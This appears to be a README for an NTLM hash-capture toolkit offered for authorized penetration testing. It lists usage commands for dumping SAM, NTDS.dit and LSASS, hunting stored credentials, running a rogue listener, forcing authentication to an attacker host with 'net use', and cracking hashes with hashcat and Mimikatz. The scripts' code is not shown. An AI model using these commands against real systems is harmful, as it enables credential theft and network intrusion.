# NTLM-Hash-Capture-Toolkit – Authorized Penetration Testing

[![License: MIT](https://img.shields.io/badge/License-MIT-yellow.svg)](https://opensource.org/licenses/MIT)
[![PowerShell](https://img.shields.io/badge/PowerShell-5.1%2B-blue)](https://github.com/PowerShell/PowerShell)
[![Platform: Windows](https://img.shields.io/badge/Platform-Windows-success)](https://www.microsoft.com/windows)
![Maintenance](https://img.shields.io/badge/Maintained%3F-yes-green.svg)

> **⚠️ LEGAL DISCLAIMER:** This toolkit is intended **ONLY** for authorized penetration testing, security research, and educational purposes in **YOUR OWN LAB ENVIRONMENT**. Unauthorized use against systems you do not own or have explicit written permission to test is **ILLEGAL** and **UNETHICAL**. The authors assume no liability for misuse.

---

## 📖 Introduction

**NTLM (NT LAN Manager)** remains a widely used authentication protocol in Windows environments, often providing an attack surface for credential theft during penetration tests. This toolkit provides **four PowerShell scripts** designed to capture NTLM hashes under different privilege levels and scenarios – all while keeping the tester's workflow simple and documented.

| Script | Privilege Required | Primary Use Case |
|--------|--------------------|------------------|
| `Audit-NTLM-Usage.ps1` | **None (Low privilege)** | Enable NTLM audit logging, collect recent NTLM authentication events, and export detailed logs for review. |
| `Get-NTLMHashes.ps1` | **High (Admin/Domain Admin)** | Extract SAM, NTDS.dit, or LSASS memory for offline hash extraction. |
| `Get-NTLM-LowPriv.ps1` | **None (Low privilege)** | Hunt for credentials in files/registry, generate network listeners, and guide LLMNR/NBT-NS poisoning. |
| `Capture-NTLM-Hashes.ps1` | **None (may require admin for sniffing)** | Real‑time capture of NetNTLMv2 hashes via HTTP listener and network sniffing. |
| `Get-NTLM-Minimal.ps1` | **None** | Lightweight file/registry scanner for quick credential checks – perfect for stealth. |

---

## ✨ Features

### 🔐 High-Privilege Extraction – `Get-NTLMHashes.ps1`
- Exports **SAM** and **SYSTEM** registry hives for offline hash dumping (with Impacket).
- Copies **NTDS.dit** from Domain Controllers.
- Creates **LSASS memory dumps** (requires additional tools like `procdump`).
- Outputs actionable instructions for hash extraction using Mimikatz or secretsdump.py.

### 🕵️ Low-Privilege Collection – `Get-NTLM-LowPriv.ps1`
- Scans running processes for cleartext passwords in command lines.
- Recursively searches user directories for credential patterns (hashes, passwords, tokens).
- Hunts for stored credentials in the current user’s registry hive.
- Generates ready‑to‑use **SMB/HTTP listener scripts** to capture live NTLMv2 hashes.
- Provides detailed guidance for **LLMNR/NBT-NS poisoning** using Responder or Inveigh.

### ⚡ Live Hash Capture – `Capture-NTLM-Hashes.ps1`
- Starts a PowerShell‑based **HTTP listener** that forces NTLM authentication and logs Type 3 (Authenticate) messages.
- Includes a **network sniffer** (admin required) that looks for `NTLMSSP` signatures on the wire.
- Automatically triggers local authentication attempts to generate hashes for testing.
- Saves captured NetNTLMv2 hashes to a text file for offline cracking.

### 🧪 Minimal Scanner – `Get-NTLM-Minimal.ps1`
- Ultra‑lightweight version of the low‑priv scanner.
- Searches only the most common locations (Desktop, Documents, Temp) for credential patterns.
- Checks a few registry keys for stored passwords.
- Ideal for quick situational awareness when every byte counts.

---

## 📋 Requirements

- **Windows 7 / Server 2008 R2 or later** (PowerShell 5.1+ recommended).
- **Python 3.x** (optional – for full Responder/Impacket integration).
- **Administrator privileges** only for `Get-NTLMHashes.ps1` and the sniffing mode of `Capture-NTLM-Hashes.ps1`.

---

## 🚀 Quick Start

1. **Clone the repository**
   ```powershell
   git clone https://github.com/InfoSecAntara/NTLM-Hash-Capture-Toolkit/
   cd NTLM-Hash-Capture-Toolkit
   ```
   
Choose your scenario

I have admin rights – extract system hashes

```
.\Get-NTLMHashes.ps1 -Source SAM       # exports SAM + SYSTEM
.\Get-NTLMHashes.ps1 -Source NTDS       # copies ntds.dit (DC only)
.\Get-NTLMHashes.ps1 -Source LSASS      # creates LSASS dump instructions
```

I have no admin rights – perform low‑priv collection
```
.\Get-NTLM-LowPriv.ps1 -Method All -StealthMode
```

I want to capture live NTLMv2 hashes now
```
.\Capture-NTLM-Hashes.ps1 -Mode Responder -Duration 300
```

I need a quick, quiet scan
```
.\Get-NTLM-Minimal.ps1
```

Crack captured hashes
After capturing hashes (e.g., from Capture-NTLM-Hashes.ps1), use Hashcat:

```
hashcat -m 5600 captured_hashes.txt rockyou.txt
```

## 📚 Detailed Script Usage
1. Get-NTLMHashes.ps1
```
SYNTAX
    Get-NTLMHashes.ps1 [[-Source] <String>] [[-OutputPath] <String>] [-NoExport]
```

PARAMETERS
    -Source        SAM | NTDS | LSASS | All (default: All)
    -OutputPath    Custom output file path
    -NoExport      Skip CSV export, display only
Note: This script does not extract the actual hashes – it prepares the necessary files for tools like Impacket's secretsdump.py or Mimikatz.

2. Get-NTLM-LowPriv.ps1
```
SYNTAX
    Get-NTLM-LowPriv.ps1 [[-Method] <String>] [[-OutputPath] <String>] [-StealthMode]
```

PARAMETERS
    -Method        Network | Memory | Files | Registry | All (default: All)
    -OutputPath    Custom output directory
    -StealthMode   Enable clipboard monitoring & COM enumeration (slower, more thorough)
Findings are saved to .\NTLM_Capture_<timestamp>\ as CSV/HTML reports.

3. Capture-NTLM-Hashes.ps1
```
SYNTAX
    Capture-NTLM-Hashes.ps1 [[-Mode] <String>] [[-Duration] <Int32>] [[-Interface] <String>] [[-OutputFile] <String>]
```

- PARAMETERS
    -Mode      Responder | SMBRelay | Sniffing (default: Responder)
    -Duration  How long to listen (seconds) – default 300
    -Interface Network adapter name (for Responder mode)
    -OutputFile File to save captured hashes
    
- Responder Mode: Starts a PowerShell HTTP listener that forces NTLM authentication.
- SMBRelay Mode: Provides instructions for Impacket’s ntlmrelayx.py.
- Sniffing Mode: Attempts to sniff raw packets for NTLMSSP (requires admin).

4. Get-NTLM-Minimal.ps1
```
SYNTAX
    Get-NTLM-Minimal.ps1 [[-OutputPath] <String>]
```

PARAMETERS
    -OutputPath    Custom output directory (default: ".\NTLM_Results")
Runs a fast, focused scan of user files and registry. Outputs two CSV files: File_Findings.csv and Registry_Findings.csv.

5. Audit-NTLM-Usage.ps1 – NTLM Event Logging & Analysis

### Local audit
```
SYNTAX
.\Audit-NTLM-Usage.ps1 -ExportFormat CSV -OutputPath ".\NTLM_Audit.csv"
```

### Remote audit on multiple computers
```
SYNTAX
.\Audit-NTLM-Usage.ps1 -ComputerName "PC01", "PC02" -DaysBack 7 -ExportFormat HTML
```
This script enables NTLM audit logging on the local machine (or remote computers), collects recent NTLM authentication events (Event ID 4624 with Logon Type 3 and NTLM authentication package), and exports the details to a structured file for review. It’s an essential first step for blue teams and penetration testers to understand NTLM usage in the environment before attempting hash capture.

## 🧪 Lab Testing Scenario
Attacker VM (Windows, no admin needed):

```
.\Capture-NTLM-Hashes.ps1 -Mode Responder -Duration 120
Victim VM (or same machine in another window):
```

```
net use \\ATTACKER-NAME\IPC$
Attacker console displays captured NetNTLMv2 hash and saves it to captured_hashes.txt.
```

Crack offline:
```
hashcat -m 5600 captured_hashes.txt rockyou.txt
```

## 🧰 External Tools Integration
| Tool | Purpose | Integration |
|------|---------|-------------|
| **Impacket** | Offline hash extraction | `secretsdump.py -sam sam.save -system system.save LOCAL` |
| **Mimikatz** | LSASS memory hash extraction |	`sekurlsa::logonpasswords` |
| **Responder** | LLMNR/NBT-NS poisoning	| Use alongside `Get-NTLM-LowPriv.ps1 instructions.` |
| **Inveigh** | PowerShell spoofer | `Invoke-Inveigh -ConsoleOutput Y` |
| **Hashcat** | NetNTLMv2 password cracking | `hashcat -m 5600 hash.txt wordlist.txt` |

## 🧑‍⚖️ Legal & Ethical Guidelines
This toolkit is designed exclusively for:

- Penetration testers with written authorization.
- Security researchers in isolated lab environments.
- Defenders testing their own network’s resilience.

# You MUST NOT use these scripts against any system without explicit permission. Always follow your organization’s Rules of Engagement and local laws.
